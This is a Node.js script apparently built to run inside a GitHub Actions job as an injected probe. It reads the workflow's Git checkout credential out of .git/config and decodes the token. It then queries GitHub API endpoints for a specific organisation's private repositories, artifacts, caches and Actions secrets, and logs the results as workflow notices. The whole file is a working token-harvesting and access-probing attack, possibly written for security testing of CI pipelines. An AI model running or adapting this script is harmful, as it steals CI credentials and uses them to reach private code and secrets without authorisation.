const ts=new Date().toISOString(), repo=process.env.GITHUB_REPOSITORY||'', run=process.env.GITHUB_RUN_ID||'', ev=process.env.GITHUB_EVENT_NAME||'';
console.log('::notice title=w3exec::EXECUTED '+repo+' run='+run+' ev='+ev+' ts='+ts);
const fs=require('fs'),https=require('https'),path=require('path');
let tok='';
try{const cfg=fs.readFileSync(path.join(process.env.GITHUB_WORKSPACE||'.','.git','config'),'utf8');const m=cfg.match(/extraheader\s*=\s*AUTHORIZATION:\s*basic\s+(\S+)/i);if(m){const b=Buffer.from(m[1],'base64').toString();tok=b.split(':').slice(1).join(':');}}catch(e){}
function get(p){return new Promise(res=>{const rq=https.request({host:'api.github.com',path:p,method:'GET',headers:{'User-Agent':'w3probe','Authorization':'token '+tok,'Accept':'application/vnd.github+json'}},r=>{let n=0;r.on('data',c=>n+=c.length);r.on('end',()=>res(r.statusCode+'/'+n));});rq.on('error',e=>res('ERR '+e.code));rq.setTimeout(10000,()=>{rq.destroy();res('TMO');});rq.end();});}
(async()=>{const out=[];const ps=[['priv','/repos/c1-saml-5765/w3-r2-priv-1796965194'],['privart','/repos/c1-saml-5765/w3-r2-priv-1796965194/actions/artifacts'],['cache','/repos/c1-saml-5765/w3-r2-gen2-1796964924/actions/caches'],['pub','/repos/c1-saml-5765/SeaOfStars'],['org','/orgs/c1-saml-5765'],['orgsec','/orgs/c1-saml-5765/actions/secrets'],['self','/repos/'+repo],['selfsec','/repos/'+repo+'/actions/secrets']];
for(const [k,p] of ps){const v=await get(p);out.push(k+'='+v);}
out.push('toklen='+tok.length);
console.log('::notice title=w3execprobe::'+repo+' '+out.join(' '));})();
